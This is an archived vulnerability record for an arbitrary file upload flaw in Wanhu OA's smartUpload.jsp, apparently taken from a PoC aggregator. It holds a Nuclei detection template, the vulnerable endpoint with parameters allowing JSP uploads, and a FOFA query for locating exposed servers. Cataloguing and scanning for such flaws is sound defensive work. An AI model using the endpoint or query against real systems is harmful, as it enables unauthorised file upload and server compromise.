---
title: 'wanhuoa-smartupload-file-upload: Wanhu OA smartUpload.jsp - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhuoa-smartupload-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/jCYbfx1cxF1uhdOWjrFd-WE5-s4uPZ8z_Bvv5MvSQzhwEcIcA8ANSw399uSWoyglGF9Vrkg6FKev5xvRCGrNW8qprevmzx62P_lRWw_1Y06SUQodL-qG
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-smartUpload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1276891.html
- https://qkl.seebug.org/vuldb/ssvid-89504
- https://www.zixuephp.com/html/hkgf/2015_04/28356.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-smartUpload-fileupload.yaml
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2014-063888
- https://qkl.seebug.org/appdir/ezOFFICE
---

# wanhuoa-smartupload-file-upload: Wanhu OA smartUpload.jsp - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jCYbfx1cxF1uhdOWjrFd-WE5-s4uPZ8z_Bvv5MvSQzhwEcIcA8ANSw399uSWoyglGF9Vrkg6FKev5xvRCGrNW8qprevmzx62P_lRWw_1Y06SUQodL-qG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wanhu OA smartUpload.jsp file has a file upload interface and does not filter file types, resulting in arbitrary file upload vulnerabilities. Malicious JSP files can be uploaded directly.

## PoC

```yaml
id: wanhuoa-smartupload-file-upload

info:
  name: Wanhu OA smartUpload.jsp - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Wanhu OA smartUpload.jsp file has a file upload interface and does not filter file types, resulting in arbitrary file upload vulnerabilities. Malicious JSP files can be uploaded directly.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20smartUpload.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md?plain=1#L24
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: wanhu,oa,smartupload,file-upload,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/defaultroot/extension/smartUpload.jsp?path=information&fileName=infoPicName&saveName=infoPicSaveName&tableName=infoPicTable&fileMaxSize=0&fileMaxNum=0&fileType=gif,jpg,bmp,jsp,png&fileMinWidth=0&fileMinHeight=0&fileMaxWidth=0&fileMaxHeight=0"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "请选择要上传的文件"
          - "<TITLE>上传附件</TITLE>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f9a2fced2763f98d32131e0d29d4113e01c6ab71eff11c2bcf8c19da50369adc022100fa758dceaa3d4ee6a9af4936949977b97128786a970ed862708629bed5e849b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhuoa-smartupload-file-upload-wanhu-oa-smartupload-jsp-arbitrary-file-upload.yaml`](../../pocs/2025/2025_wanhuoa-smartupload-file-upload-wanhu-oa-smartupload-jsp-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhuoa-smartupload-file-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-smartUpload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1276891.html
- https://qkl.seebug.org/vuldb/ssvid-89504
- https://www.zixuephp.com/html/hkgf/2015_04/28356.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-smartUpload-fileupload.yaml
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2014-063888
- https://qkl.seebug.org/appdir/ezOFFICE
